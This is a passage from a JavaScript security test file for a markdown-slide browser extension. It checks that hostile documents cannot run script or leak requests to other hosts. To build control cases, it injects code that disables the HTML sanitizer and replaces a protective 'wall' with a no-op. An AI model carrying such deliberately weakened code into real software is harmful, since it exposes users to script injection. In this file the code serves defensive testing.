    await wait(seconds * 1000);
    const ran = await p.site("window.__pwned || ''").catch(() => "gone"), works = await p.ours("const d = root.querySelector('.sd-w-strip').getBoundingClientRect(), e = root.elementFromPoint(d.x + d.width / 2, d.y + d.height / 2); return !!e && !!e.closest('.sd-w-strip') && !e.closest('.sd-slide') && !root.querySelector('.sd-slide [data-do]') && ![...root.querySelectorAll('.sd-slide *')].some((x) => [...x.classList].some((c) => /^sd-w-(?!text$|plain$)/i.test(c))) && root.querySelectorAll('.sd-w-nav, .sd-w-by, .sd-w-say, .sd-w-strip, .sd-w-toc').length === 5").catch(() => false);
    if (ran) seen.ran.push(at + " " + ran);
    if (!opened) seen.blank.push(at); else if (!works) seen.shut.push(at);
    await p.close();
    seen.leaks.push(...s.leaks.splice(0));
  }
  return seen;
}
const CLEANING_OFF = `\nself.SD_RAW = 1; const real = self.onmessage; self.onmessage = (m) => { let html = "too deep"; try { html = marked.parse(m.data.text); } catch (e) {} self.postMessage({ id: m.data.id, body: '<section class="sd-slide">' + html + "</section>", css: "" }); };`;
async function without(s, walls) {
  const dir = build(fs.mkdtempSync(path.join(os.tmpdir(), "sd-ext-bare-")));
  if (walls.includes("cleaning")) fs.appendFileSync(path.join(dir, "worker.js"), CLEANING_OFF);
  if (walls.includes("wall")) fs.writeFileSync(path.join(dir, "wall.js"), "self.SpacedownWall = function (body) { return body; };");
  // document.js drops scripts and frames by itself: a part of the second wall.
  if (walls.includes("wall")) { const f = path.join(dir, "document.js"), t = fs.readFileSync(f, "utf8"), n = t.replace(/^.*querySelectorAll\("script, style, meta.*$/m, ""); assert.notStrictEqual(n, t); fs.writeFileSync(f, n); }
  const browser = await launch(dir);
  try { return await attack(browser, s, 1); } finally { await browser.close(); fs.rmSync(dir, { recursive: true, force: true }); }
}
test("hostile: all walls. Nothing runs, nothing leaves, the controls work", async (b, s) => {
  assert.deepStrictEqual(await attack(b, s, 1), { ran: [], leaks: [], shut: [], blank: [] });
});
test("hostile: the cleaning is off. The second wall alone holds", async (b, s) => {
  const seen = await without(s, ["cleaning"]); assert.deepStrictEqual({ ran: seen.ran, leaks: seen.leaks, blank: seen.blank }, { ran: [], leaks: [], blank: [] });
});
test("hostile: the second wall is off. The cleaning alone holds", async (b, s) => {
  const seen = await without(s, ["wall"]); assert.deepStrictEqual({ ran: seen.ran, leaks: seen.leaks, blank: seen.blank }, { ran: [], leaks: [], blank: [] });
});
test("hostile: no walls, the control. The attacks work", async (b, s) => {
  const seen = await without(s, ["cleaning", "wall"]);
  console.log(`     ran in ${seen.ran.length} pages, ${seen.leaks.length} requests to another host`);
  assert(seen.ran.length >= 3 && seen.leaks.length >= 5, JSON.stringify(seen));
});

(async () => {
  const out = build(fs.mkdtempSync(path.join(os.tmpdir(), "sd-ext-"))), started = Date.now(), count = tests.length;
  let failed = 0;
  // The longest one starts first.
  tests.sort((x, y) => /^no press/.test(y[0]) - /^no press/.test(x[0]));
  await Promise.all(Array.from({ length: Math.min(os.cpus().length < 6 ? 2 : 3, count) }, async () => {
    const s = await serve(), b = await launch(out);
    for (let next; (next = tests.shift());) {
      const [name, act] = next, from = Date.now(), seconds = () => ` (${((Date.now() - from) / 1000).toFixed(1)} s)`;
      try { await act(b, s); console.log("ok   " + name + seconds()); } catch (e) { failed++; console.log("FAIL " + name + seconds() + ": " + String(e.message).replace(/\s+/g, " ").slice(0, 200) + "\n     " + String(e.stack).split("\n").slice(0, 14).join("\n     ").slice(0, 1600)); }
    }
    await b.close(); s.close();
  }));
  fs.rmSync(out, { recursive: true, force: true });
  console.log(`extension browser: ${count - failed} passed, ${failed} failed, ${Math.round((Date.now() - started) / 1000)} s`);
  process.exit(failed ? 1 : 0);
})();
